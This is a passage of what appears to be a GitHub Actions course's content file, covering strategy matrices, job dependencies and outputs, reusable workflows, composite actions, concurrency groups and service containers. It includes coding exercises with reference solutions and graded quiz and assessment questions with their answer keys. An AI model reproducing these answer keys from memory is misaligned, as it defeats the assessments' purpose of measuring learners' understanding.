Expand it in your head the way GitHub does:

1. **Cross product** of the listed variables: 2 operating systems x 2 versions = 4 combinations.
2. **exclude** removes combinations that match all the keys in an entry: Windows with Node 22 goes, leaving 3.
3. **include** entries are processed next. An entry that does not overwrite any of the original matrix values is **added** to every combination it fits: \`coverage: true\` joins the existing Ubuntu/24 combination. An entry that cannot be added to any original combination, here macOS/24 since \`macos-latest\` is not an original \`os\` value, becomes a **new** combination.

Result: four jobs, Ubuntu/22, Ubuntu/24 with coverage, Windows/24 and macOS/24. Each appears as its own check, named with the matrix values.

## Failing fast or not

With the default \`fail-fast: true\`, the first failing matrix job cancels the others that are still queued or running. That saves minutes when every failure is the same bug. Set \`fail-fast: false\` when you need the full picture, for example "does it fail only on Windows?". \`max-parallel\` limits how many matrix jobs run at once, useful when tests hit a rate-limited service. \`continue-on-error: true\` on a job lets an experimental combination, such as a pre-release runtime, fail without failing the workflow.

## Reports and artifacts

A red check is the start of debugging, not the end. Make results easy to read:

\`\`\`yaml
      - run: npx vitest run --reporter=junit --outputFile=reports/junit.xml
      - name: Upload test report
        if: \${{ !cancelled() }}
        uses: actions/upload-artifact@v7
        with:
          name: test-report-\${{ matrix.os }}-node\${{ matrix.node }}
          path: reports/
          retention-days: 14
      - name: Summary
        if: always()
        shell: bash
        run: echo "### Tests finished on \${{ matrix.os }} / Node \${{ matrix.node }}" >> "$GITHUB_STEP_SUMMARY"
\`\`\`

(These are Vitest's reporter flags; other test runners use different ones, so check their documentation.) Note two details. The upload step uses \`if: \${{ !cancelled() }}\` so the report is uploaded **even when tests fail**, which is precisely when you need it. And artifact names must be **unique within a run**: artifacts are immutable, so two matrix jobs uploading \`test-report\` would collide. Including matrix values in the name avoids that. Artifacts are kept for 90 days by default; set \`retention-days\` lower for bulky files. Text appended to \`$GITHUB_STEP_SUMMARY\` appears as Markdown on the run's summary page.

## Requiring a matrix in branch protection

Matrix check names include their values, so adding Node 26 would change the set of checks that branch protection must list. A common pattern is one small summary job that depends on the matrix and is the only required check:

\`\`\`yaml
  ci-passed:
    needs: test
    if: always()
    runs-on: ubuntu-latest
    steps:
      - run: test "\${{ needs.test.result }}" = "success"
\`\`\`

\`needs.test.result\` is \`success\` when every matrix job succeeded. Do not rely on it to catch a failure you have allowed with \`continue-on-error\`. The \`if: always()\` makes the job report a real failure instead of being skipped, which matters because a skipped job counts as passing.

If the workflow has the \`changes\` job from the triggers lesson, that version would block a documentation-only pull request, because \`test\` is skipped. Accept a skipped \`test\` only when \`changes\` succeeded and reported no code changes:

\`\`\`yaml
  ci-passed:
    needs: [changes, test]
    if: always()
    runs-on: ubuntu-latest
    steps:
      - shell: bash
        env:
          CHANGES: \${{ needs.changes.result }}
          CODE: \${{ needs.changes.outputs.code }}
          TEST: \${{ needs.test.result }}
        run: |
          [[ "$CHANGES" == "success" ]] || exit 1
          if [[ "$CODE" == "false" ]]; then
            [[ "$TEST" == "skipped" ]]
          else
            [[ "$TEST" == "success" ]]
          fi
\`\`\`

## Misconception: "more combinations means more confidence"

Every combination costs minutes, and Windows and macOS runners cost more than Linux for private repositories. Test the combinations users actually run, and keep exotic ones on a schedule rather than on every pull request.

## Try it

Write the matrix above in a throwaway repository and predict the job list before pushing. The exercise below implements the same expansion rules so you can check yourself offline.`,
          keyTerms: [
            { term: "Strategy matrix", definition: "Variables under strategy.matrix whose combinations each create a job." },
            { term: "fail-fast", definition: "Matrix setting, true by default, that cancels remaining matrix jobs when one fails." },
            { term: "Artifact retention", definition: "How long uploaded artifacts are kept; 90 days by default and configurable per upload." },
          ],
          exercise: {
            type: "code",
            language: "javascript",
            title: "Expand a strategy matrix",
            prompt: "Write `expandMatrix(matrix)` returning an array of combination objects.\n\n1. Variables are every key except `include` and `exclude`. Build their cross product. (No variables means no base combinations.)\n2. Remove any combination for which some `exclude` entry matches on **all** of that entry's keys.\n3. For each `include` entry in order: it fits an original combination when every key that is an original variable has the same value. Merge the entry into **every** original combination it fits (later includes may overwrite values added by earlier includes). If it fits none, append a copy as a new combination. Only the combinations left after step 2 count as originals.\n\nOrder of the result does not matter to the tests.",
            starter: "function expandMatrix(matrix) {\n  const combos = [];\n  return combos;\n}",
            solution: "function expandMatrix(matrix) {\n  const vars = Object.keys(matrix).filter((k) => k !== \"include\" && k !== \"exclude\");\n  let combos = vars.length ? [{}] : [];\n  for (const k of vars) {\n    const next = [];\n    for (const c of combos) {\n      for (const v of matrix[k]) next.push(Object.assign({}, c, { [k]: v }));\n    }\n    combos = next;\n  }\n  const exclude = matrix.exclude || [];\n  combos = combos.filter((c) => !exclude.some((e) => Object.keys(e).every((k) => c[k] === e[k])));\n  const originals = combos.length;\n  for (const inc of matrix.include || []) {\n    let added = false;\n    for (let i = 0; i < originals; i++) {\n      const c = combos[i];\n      const fits = Object.keys(inc).every((k) => !vars.includes(k) || c[k] === inc[k]);\n      if (fits) {\n        Object.assign(c, inc);\n        added = true;\n      }\n    }\n    if (!added) combos.push(Object.assign({}, inc));\n  }\n  return combos;\n}",
            tests: [
              { name: "cross product", check: "expandMatrix({ os: ['ubuntu', 'windows'], node: [22, 24] }).length === 4" },
              { name: "exclude removes matching combinations", check: "(r => r.length === 3 && !r.some(c => c.os === 'windows' && c.node === 22))(expandMatrix({ os: ['ubuntu', 'windows'], node: [22, 24], exclude: [{ os: 'windows', node: 22 }] }))" },
              { name: "include adds keys or creates a combination", check: "(r => r.map(c => Object.keys(c).sort().map(k => k + '=' + c[k]).join(',')).sort().join(' | '))(expandMatrix({ os: ['ubuntu', 'windows'], node: [22, 24], exclude: [{ os: 'windows', node: 22 }], include: [{ os: 'ubuntu', node: 24, coverage: true }, { os: 'macos', node: 24 }] })) === 'coverage=true,node=24,os=ubuntu | node=22,os=ubuntu | node=24,os=macos | node=24,os=windows'" },
              { name: "GitHub docs fruit example", check: "(r => r.map(c => Object.keys(c).sort().map(k => k + '=' + c[k]).join(',')).sort().join(' | '))(expandMatrix({ fruit: ['apple', 'pear'], animal: ['cat', 'dog'], include: [{ color: 'green' }, { color: 'pink', animal: 'cat' }, { fruit: 'apple', shape: 'circle' }, { fruit: 'banana' }, { fruit: 'banana', animal: 'cat' }] })) === 'animal=cat,color=pink,fruit=apple,shape=circle | animal=cat,color=pink,fruit=pear | animal=cat,fruit=banana | animal=dog,color=green,fruit=apple,shape=circle | animal=dog,color=green,fruit=pear | fruit=banana'" },
              { name: "a partial exclude removes every match", check: "(r => r.length === 2 && r.every(c => c.os === 'ubuntu'))(expandMatrix({ python: ['3.12', '3.13'], os: ['ubuntu', 'windows'], exclude: [{ os: 'windows' }] }))" },
              { name: "include can add back an excluded combination", check: "expandMatrix({ os: ['ubuntu', 'windows'], node: [22, 24], exclude: [{ os: 'windows', node: 22 }], include: [{ os: 'windows', node: 22 }] }).length === 4" },
              { name: "include-only matrix", check: "expandMatrix({ include: [{ site: 'a' }, { site: 'b' }] }).length === 2" },
            ],
            hints: ["Build the cross product one variable at a time, copying each partial combination.", "Remember how many combinations existed before processing include, and only merge into those."],
          },
          check: [
            {
              type: "scenario",
              scenario: "A matrix tests 3 Python versions on 2 operating systems with default settings. The Python 3.12 / Windows job fails after 40 seconds because of a path-separator bug.",
              prompt: "What happens to the other matrix jobs, and what would you change to see all results?",
              options: [
                "They keep running; you would add `max-parallel: 1` to see results one at a time",
                "Queued and running jobs are cancelled; set `fail-fast: false`",
                "They are retried automatically; set `continue-on-error: false` to stop retries",
                "They all fail as well, because matrix jobs share one runner and one workspace",
              ],
              answer: 1,
              feedback: [
                "With fail-fast on by default, other jobs are cancelled, and max-parallel only limits concurrency.",
                "Correct. fail-fast defaults to true and cancels the rest; turning it off shows which combinations really fail.",
                "Actions does not retry failed jobs automatically, and continue-on-error is about tolerating failure.",
                "Each matrix job is a separate job on its own runner.",
              ],
              explain: "fail-fast: true cancels the remaining matrix jobs; false lets every combination report.",
            },
            {
              type: "single",
              prompt: "Two jobs in a matrix both run `actions/upload-artifact` with `name: coverage`. What goes wrong?",
              options: [
                "The second upload fails: artifact names must be unique within a run",
                "Both uploads succeed and the files are merged into one artifact",
                "The second upload silently replaces the first one without a warning",
                "Nothing; the artifact names are scoped to each matrix job separately",
              ],
              answer: 0,
              feedback: [
                "Correct. Artifacts are immutable and names are unique per run, so include matrix values in the name.",
                "Uploads are not merged. Download several artifacts and merge them yourself if needed.",
                "Replacing requires opting in with the overwrite input and still creates a new artifact. By default the upload conflicts.",
                "Names are unique across the whole workflow run, not per job.",
              ],
              explain: "Give each matrix job a unique artifact name, for example by including matrix values.",
            },
          ],
          takeaways: [
            "A matrix is a cross product; exclude removes combinations, then include extends or adds them.",
            "fail-fast: true saves minutes; fail-fast: false shows exactly which combinations fail.",
            "Upload reports with if: !cancelled() so they exist when tests fail, and keep artifact names unique.",
          ],
          resources: [
            { title: "GitHub Docs: Running variations of jobs in a workflow", url: "https://docs.github.com/en/actions/how-tos/write-workflows/choose-what-workflows-do/run-job-variations", note: "Matrix include, exclude and fail-fast" },
            { title: "actions/upload-artifact", url: "https://github.com/actions/upload-artifact", note: "Inputs, retention and naming rules" },
          ],
        },
      ],
      assessment: {
        passMark: 0.7,
        questions: [
          {
            type: "scenario",
            scenario: "`on: push: paths: ['src/**', '!src/**/*.test.js']`. A push changes only `src/utils/date.test.js` and `README.md`.",
            prompt: "Does the workflow run?",
            options: [
              "Yes, because src/utils/date.test.js matches the first pattern",
              "No; the last matching pattern excludes the test file",
              "Yes, because README.md is a root file and roots always trigger",
              "No, because negative patterns are not allowed in push path filters",
            ],
            answer: 1,
            feedback: [
              "It matches the first pattern, but the later negation matches too, and the last match wins.",
              "Correct. The test file ends up excluded, README.md is never included, so no file triggers the workflow.",
              "No such rule exists. README.md matches neither pattern.",
              "Negative patterns with ! are allowed and are how you exclude within a list.",
            ],
            explain: "Evaluate patterns in order per file; the workflow runs only if at least one file ends up included.",
          },
          {
            type: "multi",
            prompt: "Which practices make CI dependency installs reproducible? Select all that apply.",
            options: [
              "Committing package-lock.json and running npm ci",
              "Installing with pip --require-hashes from a fully pinned file",
              "Running npm install so the lockfile picks up the newest releases",
              "Pinning the runtime with node-version-file or python-version-file",
              "Caching node_modules under a key that never changes",
            ],
            answers: [0, 1, 3],
            feedback: [
              "Correct. npm ci installs exactly what the lockfile records and fails on drift.",
              "Correct. Hash-checking mode pins every version and verifies every download.",
              "This lets versions drift during the build, which is what you are trying to avoid.",
              "Correct. The runtime version is part of the environment and should be pinned too.",
              "A fixed key keeps restoring whatever was saved first, even after the lockfile changes. A cache is for speed, not reproducibility.",
            ],
            explain: "Pin the runtime, pin dependencies in a lockfile, and use install commands that refuse to drift.",
          },
          {
            type: "code",
            prompt: "Complete the cache key so that it changes whenever the npm lockfile changes.",
            language: "text",
            code: "key: npm-${{ runner.os }}-${{ ____('package-lock.json') }}",
            accept: ["hashFiles"],
            explain: "hashFiles returns a SHA-256 hash of the matched files, so any lockfile change produces a new key.",
          },
          {
            type: "single",
            prompt: "A matrix has `os: [ubuntu-latest, windows-latest]` and `node: [22, 24]`, plus one include entry with `os: ubuntu-latest`, `node: 24` and `experimental: true`. How many jobs run?",
            options: [
              "Five, because every include entry always creates one more job",
              "Four, and the Ubuntu/Node 24 job gains experimental: true",
              "Two, because include replaces the cross product",
              "Four, and every job gains experimental: true",
            ],
            answer: 1,
            feedback: [
              "The include entry fits an existing combination without overwriting original values, so it is merged rather than added as a new job.",
              "Correct. The entry matches Ubuntu/24 exactly and only adds a new key there.",
              "include never removes combinations; it extends or adds them.",
              "It fits only the combination whose os and node both match.",
            ],
            explain: "An include entry merges into every original combination whose original values it matches, and becomes a new job only if it fits none.",
          },
          {
            type: "debug",
            prompt: "Developers complain that test reports are missing exactly when tests fail. Click the line to change.",
            language: "text",
            code: "- run: npm test\n- name: Upload report\n  if: success()\n  uses: actions/upload-artifact@v7\n  with:\n    name: report-${{ matrix.node }}\n    path: reports/",
            answerLine: 3,
            fix: "  if: ${{ !cancelled() }}",
            explain: "success() skips the upload when the test step fails. Use !cancelled() or always() so the report is uploaded on failure too.",
          },
          {
            type: "scenario",
            scenario: "A pull request run restored a cache through the restore key `npm-Linux-`. The log shows `cache-hit: false`. A teammate wants to skip `npm ci` whenever any cache is restored to save time.",
            prompt: "What is the best response?",
            options: [
              "Agree, because a restored cache already contains every package",
              "Disagree: a prefix match is older, so npm ci must still run",
              "Agree, but only for pull requests, since they cannot save caches",
              "Disagree: caches are never restored for pull request runs",
            ],
            answer: 1,
            feedback: [
              "A prefix match restores an older cache that may be missing or have different versions.",
              "Correct. Restore keys give a head start; the install step makes the result match the lockfile.",
              "Pull requests can restore caches, and stale dependencies are just as wrong there.",
              "Pull requests can restore caches from their own branch, the base branch and the default branch.",
            ],
            explain: "Always run the install step; caching only reduces how much it has to download.",
          },
        ],
      },
    },
    {
      id: "workflow-design",
      title: "Workflow design",
      summary: "Connect jobs with needs, outputs and conditions; reuse logic with reusable workflows and composite actions; control overlap with concurrency; test against real services; and keep dependencies current with Dependabot.",
      lessons: [
        {
          id: "needs-outputs-and-conditions",
          title: "Job dependencies, outputs and conditions",
          objectives: [
            "Order jobs into stages with needs and predict which jobs run after a failure",
            "Pass values between steps and jobs with GITHUB_OUTPUT and job outputs",
            "Write if conditions using contexts, expressions and status functions",
          ],
          body: `Real pipelines are graphs, not lists: lint and test in parallel, build only if both pass, deploy only from main, notify someone if anything failed. Three features express that graph: \`needs\`, outputs and \`if\`.

## A worked pipeline

\`\`\`yaml
jobs:
  version:
    runs-on: ubuntu-latest
    outputs:
      version: \${{ steps.read.outputs.version }}
    steps:
      - uses: actions/checkout@v7
      - id: read
        shell: bash
        run: echo "version=$(node -p "require('./package.json').version")" >> "$GITHUB_OUTPUT"

  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
      - run: npm ci && npm test

  build:
    needs: [version, test]
    if: github.event_name == 'push' && github.ref == 'refs/heads/main'
    runs-on: ubuntu-latest
    steps:
      - env:
          VERSION: \${{ needs.version.outputs.version }}
        run: echo "Building version $VERSION"

  notify:
    needs: [build]
    if: \${{ failure() }}
    runs-on: ubuntu-latest
    steps:
      - run: echo "Something upstream failed in run \${{ github.run_id }}"
\`\`\`

\`version\` and \`test\` start together. \`build\` waits for both (\`needs\`) and then checks its condition. \`notify\` runs only when something it depends on, directly or indirectly, failed.

## Outputs: from step to job to job

A step writes \`name=value\` lines to the file whose path is in \`$GITHUB_OUTPUT\`. The step needs an \`id\` so others can read \`steps.<id>.outputs.<name>\`. A job republishes the values it wants to share under \`outputs\`, and a dependent job reads them through \`needs.<job>.outputs.<name>\`. Outputs are strings; keep them small, and use artifacts for files.

## Conditions and status functions

Every job and step has an implicit \`if: success()\`: run only if everything before succeeded. You can replace it:

| Function | True when |
|---|---|
| \`success()\` | No earlier step (or needed job) failed or was cancelled |
| \`failure()\` | An earlier step, or any ancestor job, failed |
| \`cancelled()\` | The workflow run was cancelled |
| \`always()\` | Always, even when cancelled |

In an \`if\`, the \`\${{ }}\` wrapper is optional, so \`if: github.ref == 'refs/heads/main'\` works. One exception: an expression starting with \`!\` must be wrapped, as in \`if: \${{ !cancelled() }}\`, because a bare \`!\` has a special meaning in YAML. Expressions can read **contexts** such as \`github\`, \`env\`, \`vars\`, \`needs\`, \`matrix\`, \`inputs\` and \`steps\`, and call functions such as \`contains()\`, \`startsWith()\` and \`format()\`.

## Misconception: "if: always() is the safe choice for cleanup and reports"

\`always()\` also runs when someone cancels the run, which can mean a deploy or a long upload starts after a person deliberately stopped the pipeline. For reports, \`!cancelled()\` is usually what you mean: run on success or failure, but respect cancellation. Keep \`always()\` for genuine cleanup, such as releasing a lock, and for a required summary job. That job must report a failure even when the run is cancelled, because a skipped required check counts as passing.

A second trap: when a job in \`needs\` fails, its dependants are **skipped**, not failed. A required check on a skipped deploy job can therefore look "fine". Put the checks you care about on jobs that actually ran.

## Inspecting contexts safely

When a condition behaves strangely, print the context it reads. Pass it through an environment variable rather than putting the expression in the script, because event data can contain attacker-controlled text (module 4 explains why):

\`\`\`yaml
- name: Dump event for debugging
  env:
    EVENT_JSON: \${{ toJSON(github.event) }}
  run: echo "$EVENT_JSON"
\`\`\`

\`toJSON\` turns any context into readable JSON. A dependent job can also inspect \`needs.<job>.result\`, which is \`success\`, \`failure\`, \`cancelled\` or \`skipped\`, when you need finer control than the status functions give.

## Try it: write outputs like a runner does

\`$GITHUB_OUTPUT\` is just a file path. You can simulate it locally:

\`\`\`bash
cd "$(mktemp -d)"
export GITHUB_OUTPUT="$PWD/output.txt"
version="1.4.2"
echo "version=$version" >> "$GITHUB_OUTPUT"
echo "channel=stable" >> "$GITHUB_OUTPUT"
cat "$GITHUB_OUTPUT"
# Output:
# version=1.4.2
# channel=stable
\`\`\`

The runner reads that file after the step ends and turns each line into an output. The older \`::set-output\` command is deprecated, so if you meet it in old workflows, replace it with \`$GITHUB_OUTPUT\`.`,
          keyTerms: [
            { term: "needs", definition: "Job key that lists jobs which must finish successfully before this one starts." },
            { term: "Job output", definition: "A string a job publishes for dependent jobs to read through the needs context." },
            { term: "Status check function", definition: "success(), failure(), cancelled() or always(), used in if conditions." },
          ],
          exercise: {
            type: "code",
            language: "javascript",
            title: "Order jobs from needs",
            prompt: "Write `jobWaves(jobs)`. `jobs` maps job ids to arrays of the ids they need, for example `{ lint: [], test: [], build: ['lint', 'test'] }`. Return an array of **waves**: each wave is an alphabetically sorted array of jobs whose needs are all in earlier waves. The first wave holds jobs with no needs. Throw an `Error` if a job needs an unknown job or if the jobs contain a cycle.",
            starter: "function jobWaves(jobs) {\n  const waves = [];\n  return waves;\n}",
            solution: "function jobWaves(jobs) {\n  const ids = Object.keys(jobs);\n  for (const id of ids) {\n    for (const dep of jobs[id]) if (!ids.includes(dep)) throw new Error(id + \" needs unknown job \" + dep);\n  }\n  const done = new Set();\n  const waves = [];\n  while (done.size < ids.length) {\n    const wave = ids.filter((id) => !done.has(id) && jobs[id].every((d) => done.has(d))).sort();\n    if (wave.length === 0) throw new Error(\"cycle in needs\");\n    wave.forEach((id) => done.add(id));\n    waves.push(wave);\n  }\n  return waves;\n}",
            tests: [
              { name: "parallel then dependent", check: "JSON.stringify(jobWaves({ test: [], lint: [], build: ['lint', 'test'] })) === JSON.stringify([['lint', 'test'], ['build']])" },
              { name: "longer chain", check: "JSON.stringify(jobWaves({ deploy: ['build'], build: ['test'], test: [], docs: [] })) === JSON.stringify([['docs', 'test'], ['build'], ['deploy']])" },
              { name: "unknown need throws", check: "(() => { try { jobWaves({ build: ['tests'] }); return false; } catch (e) { return e instanceof Error; } })()" },
              { name: "cycle throws", check: "(() => { try { jobWaves({ a: ['b'], b: ['a'] }); return false; } catch (e) { return e instanceof Error; } })()" },
              { name: "a longer cycle throws too", check: "(() => { try { jobWaves({ start: [], a: ['b'], b: ['c'], c: ['a'] }); return false; } catch (e) { return e instanceof Error; } })()" },
              { name: "empty workflow", check: "jobWaves({}).length === 0" },
            ],
            hints: ["Repeatedly pick every unfinished job whose needs are all finished.", "If a round picks nothing while jobs remain, there must be a cycle."],
          },
          check: [
            {
              type: "scenario",
              scenario: "Jobs: `test`; `build` with `needs: test`; `deploy` with `needs: build`; and `report` with `needs: [build]` and `if: always()`. The test job fails.",
              prompt: "What happens to the other jobs?",
              options: [
                "build fails, deploy fails, report is skipped",
                "build and deploy are skipped, report runs",
                "build is skipped, deploy and report both run",
                "All three are cancelled together with the run",
              ],
              answer: 1,
              feedback: [
                "Dependants of a failed job are skipped, not failed, and report's always() lets it run.",
                "Correct. The implicit success() skips build and therefore deploy; always() overrides that for report.",
                "deploy depends on build, which was skipped, so deploy is skipped too.",
                "A failing job does not cancel the run; it skips dependants unless their conditions say otherwise.",
              ],
              explain: "Jobs have an implicit if: success(). Dependants of failed jobs are skipped unless a status function like always() or failure() overrides it.",
            },
            {
              type: "fill",
              prompt: "A step with `id: meta` runs `echo \"tag=v2.1.0\" >> \"$GITHUB_OUTPUT\"`. A later step in the same job reads the value as `${{ steps.meta.____.tag }}`.",
              accept: ["outputs"],
              explain: "Step outputs are read with steps.<id>.outputs.<name>. Jobs then republish them under outputs for needs.<job>.outputs.<name>.",
            },
          ],
          takeaways: [
            "needs turns parallel jobs into stages; dependants of a failed job are skipped unless a status function overrides it.",
            "Pass small strings with GITHUB_OUTPUT and job outputs, and files with artifacts.",
            "Prefer !cancelled() for reports; reserve always() for real cleanup and required summary jobs; wrap expressions that start with ! in ${{ }}.",
          ],
          resources: [
            { title: "GitHub Docs: Evaluate expressions in workflows and actions", url: "https://docs.github.com/en/actions/reference/workflows-and-actions/expressions", note: "Operators, functions and status checks" },
            { title: "GitHub Docs: Contexts reference", url: "https://docs.github.com/en/actions/reference/workflows-and-actions/contexts", note: "Everything available inside ${{ }}" },
          ],
        },
        {
          id: "reusable-workflows-and-composite-actions",
          title: "Reusable workflows and composite actions",
          objectives: [
            "Write a reusable workflow with inputs and secrets and call it from another workflow",
            "Package repeated steps as a local composite action",
            "Choose between a reusable workflow and a composite action for a given need",
          ],
          body: `Once you have three repositories, or three workflows in one repository, you will notice the same twenty lines of setup everywhere. GitHub Actions offers two ways to remove that copy-paste, and they solve different problems.

## Reusable workflows: share whole jobs

A **reusable workflow** is a normal workflow file with the \`workflow_call\` trigger. It declares typed inputs and the secrets it expects:

\`\`\`yaml
# .github/workflows/node-ci.yml
name: Node CI (reusable)
on:
  workflow_call:
    inputs:
      node-version:
        type: string
        default: "22"
    secrets:
      npm-token:
        required: false

permissions:
  contents: read

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-node@v7
        with:
          node-version: \${{ inputs.node-version }}
          cache: npm
          registry-url: https://registry.npmjs.org
      - run: npm ci
        env:
          NODE_AUTH_TOKEN: \${{ secrets.npm-token }}
      - run: npm test
\`\`\`

A caller uses it as a **job**, not a step:

\`\`\`yaml
# .github/workflows/ci.yml
name: CI
on: [pull_request]
permissions:
  contents: read
jobs:
  node:
    uses: ./.github/workflows/node-ci.yml
    with:
      node-version: "24"
    secrets:
      npm-token: \${{ secrets.NPM_TOKEN }}
\`\`\`

From another repository you would write \`uses: example-org/shared-workflows/.github/workflows/node-ci.yml@v1\`. Secrets are **not** passed automatically: list each one, or write \`secrets: inherit\` to pass all of the caller's secrets (only between repositories in the same organisation or enterprise). Environment variables set with \`env\` in the caller are not passed either. \`registry-url\` matters here: it makes \`setup-node\` write an \`.npmrc\` that reads \`NODE_AUTH_TOKEN\`, so \`npm ci\` can use the token. The called workflow's jobs appear in the caller's run, and the caller cannot add steps to them.

Token permissions only go down. A called workflow can reduce the \`GITHUB_TOKEN\` permissions the caller gives it, but never raise them. If a called job needs \`packages: write\`, the calling job must grant it.

## Composite actions: share steps

A **composite action** bundles steps that run **inside** the calling job, on the same runner:

\`\`\`yaml
# .github/actions/setup-project/action.yml
name: Set up project
description: Install Node.js and dependencies from the lockfile
inputs:
  node-version:
    description: Node.js version to install
    default: "22"
runs:
  using: composite
  steps:
    - uses: actions/setup-node@v7
      with:
        node-version: \${{ inputs.node-version }}
        cache: npm
    - run: npm ci
      shell: bash
\`\`\`

A job uses it as a step, after checking out the repository so the file exists: \`- uses: ./.github/actions/setup-project\`. Two rules catch people out: every \`run\` step in a composite action must declare \`shell\`, and a composite action cannot read the \`secrets\` context; pass anything sensitive in as an input from the calling workflow.

## Outputs and versions

A reusable workflow can return values. Map a job output to a workflow output under \`on.workflow_call.outputs\`, for example \`value: \${{ jobs.test.outputs.coverage }}\`, and the caller reads it as \`needs.node.outputs.coverage\`, where \`node\` is the calling job's id. When a shared workflow is used by many repositories, release it like a library: tag versions, write release notes, and treat a change to its inputs as a breaking change.

## Choosing

| Need | Use |
|---|---|
| Standard pipeline (several jobs, runners, environments) shared by many repos | Reusable workflow |
| A few setup steps repeated inside different jobs | Composite action |
| Logic that must run on the caller's runner and share its workspace | Composite action |
| Central control of which jobs run, with its own permissions and concurrency | Reusable workflow |

## Misconception: "reusing a workflow means I can't see or pin what runs"

You can and should pin it: reference a full commit SHA for shared workflows from other repositories, or a tag if you trust whoever controls it. With a SHA, changes to a shared workflow reach callers only when they update the reference, ideally through a reviewed pull request. A tag can be moved without the caller noticing.

## Try it

In a sandbox repository, move your setup steps into \`.github/actions/setup-project/action.yml\` and call it from two jobs. Then delete the \`shell: bash\` line and push: checkout runs, then the job fails when it reaches the composite action, with an error about the missing \`shell\` property. Fix it, and you have proved both the reuse and the rule.`,
          keyTerms: [
            { term: "workflow_call", definition: "The trigger that makes a workflow callable as a job from other workflows." },
            { term: "Composite action", definition: "An action whose runs.using is composite: a list of steps executed inside the caller's job." },
            { term: "secrets: inherit", definition: "Caller option that passes all of its secrets to a reusable workflow in the same organisation or enterprise." },
          ],
          exercise: {
            type: "classify",
            title: "Reusable workflow or composite action?",
            prompt: "Sort each statement by the reuse mechanism it describes.",
            categories: ["Reusable workflow", "Composite action"],
            items: [
              { text: "Is referenced with uses: at the job level, alongside with: and secrets:", category: "Reusable workflow" },
              { text: "Can define several jobs, each on its own runner", category: "Reusable workflow" },
              { text: "Receives the caller's secrets only if they are listed or passed with secrets: inherit", category: "Reusable workflow" },
              { text: "Runs its steps on the caller's runner, sharing the job's workspace", category: "Composite action" },
              { text: "Requires every run step to declare a shell", category: "Composite action" },
              { text: "Is defined in an action.yml file with runs.using set to composite", category: "Composite action" },
            ],
            explain: "Reusable workflows replace whole jobs and are triggered by workflow_call. Composite actions are step bundles that run inside the calling job.",
          },
          check: [
            {
              type: "single",
              prompt: "A reusable workflow reads `${{ secrets.DEPLOY_KEY }}`, but in the called run the value is empty. The caller's job is `uses: ./.github/workflows/deploy.yml` with no other keys. What is missing?",
              options: [
                "The called workflow must be stored in a different repository",
                "Pass it under secrets:, or use secrets: inherit",
                "Secrets are never available to reusable workflows under any settings",
                "The called workflow needs `permissions: secrets: read` at the top",
              ],
              answer: 1,
              feedback: [
                "Local reusable workflows work fine; location is not the issue.",
                "Correct. Secrets are passed explicitly or with secrets: inherit; nothing is passed by default.",
                "They are available when the caller passes them.",
                "There is no secrets permission scope. Permissions control the GITHUB_TOKEN, not secrets.",
              ],
              explain: "Reusable workflows receive only the secrets the caller passes.",
            },
            {
              type: "scenario",
              scenario: "Five jobs in a workflow each start with the same four steps: set up Node.js, restore a cache, run npm ci and print versions. They run on different runners and each needs the installed files afterwards.",
              prompt: "Which reuse mechanism fits best?",
              options: [
                "A reusable workflow, called once at the start of the pipeline",
                "A composite action used as the first step of each job",
                "A matrix whose include list contains the four steps",
                "A schedule trigger that pre-installs dependencies nightly",
              ],
              answer: 1,
              feedback: [
                "A reusable workflow runs its own jobs on its own runners, so the installed files would not be in the five jobs' workspaces.",
                "Correct. The steps run inside each job, so each job's workspace gets the installed dependencies.",
                "Matrix include entries hold variables, not steps.",
                "Each job runs on a fresh runner, so nothing installed earlier carries over.",
              ],
              explain: "Use a composite action when repeated steps must run inside each job and leave results in its workspace.",
            },
          ],
          takeaways: [
            "Reusable workflows (workflow_call) share whole jobs; callers pass inputs and secrets explicitly.",
            "Composite actions share steps that run inside the caller's job; each run step needs a shell.",
            "Pin shared workflows to a full commit SHA so changes arrive through review; a tag can move.",
          ],
          resources: [
            { title: "GitHub Docs: Reuse workflows", url: "https://docs.github.com/en/actions/how-tos/reuse-automations/reuse-workflows", note: "workflow_call, inputs, secrets and outputs" },
            { title: "GitHub Docs: Metadata syntax for GitHub Actions", url: "https://docs.github.com/en/actions/reference/workflows-and-actions/metadata-syntax", note: "action.yml reference, including composite actions" },
          ],
        },
        {
          id: "concurrency-and-service-containers",
          title: "Concurrency groups and service containers",
          objectives: [
            "Use concurrency groups to cancel superseded runs and serialise deployments",
            "Predict which runs are cancelled, pending or running in a concurrency group",
            "Run integration tests against a database in a service container",
          ],
          body: `Two practical problems appear as soon as a team pushes often. Runs for outdated commits waste minutes, and two deployments can overlap. Separately, integration tests need a real database. Concurrency groups solve the first; service containers solve the second.

## Concurrency groups

A **concurrency group** is a name. At most one run or job with that name is **in progress** at a time, and at most one waits as **pending**:

\`\`\`yaml
concurrency:
  group: ci-\${{ github.workflow }}-\${{ github.ref }}
  cancel-in-progress: true
\`\`\`

With \`cancel-in-progress: true\`, pushing a new commit to a PR branch cancels the run for the old commit, which nobody needs any more. Including \`github.ref\` in the group keeps different branches independent.

Without \`cancel-in-progress\`, a new run waits as pending while the current one finishes. If a third run arrives, the waiting one is cancelled and replaced: you always end up running the newest. That is the right shape for deployments:

\`\`\`yaml
jobs:
  deploy:
    runs-on: ubuntu-latest
    concurrency:
      group: deploy-production
      cancel-in-progress: false
    steps:
      - run: echo "Deploying \${{ github.sha }}"
\`\`\`

A deployment that is halfway through should not be killed, because that can leave servers in a mixed state. Queue the next one instead. (Newer workflow syntax also offers a \`queue\` setting to keep more than one pending run; check the workflow syntax reference if you need that.)

## Service containers

**Service containers** are Docker containers that GitHub starts alongside a job, for example a database for integration tests. They need a Linux runner.

\`\`\`yaml
jobs:
  integration:
    runs-on: ubuntu-latest
    services:
      postgres:
        image: postgres:17
        env:
          POSTGRES_USER: app
          POSTGRES_PASSWORD: example-not-a-real-password
          POSTGRES_DB: app_test
        ports:
          - 5432:5432
        options: >-
          --health-cmd "pg_isready -U app"
          --health-interval 5s
          --health-timeout 5s
          --health-retries 10
    env:
      DATABASE_URL: postgres://app:example-not-a-real-password@localhost:5432/app_test
    steps:
      - uses: actions/checkout@v7
      - run: npm ci
      - run: npm run test:integration
\`\`\`

The \`--health-cmd\` options make the runner wait until Postgres accepts connections before the steps start, which avoids the classic "connection refused" in the first test. The password is a throwaway value for a database that exists only for this job, so it can live in the file; production credentials never should.

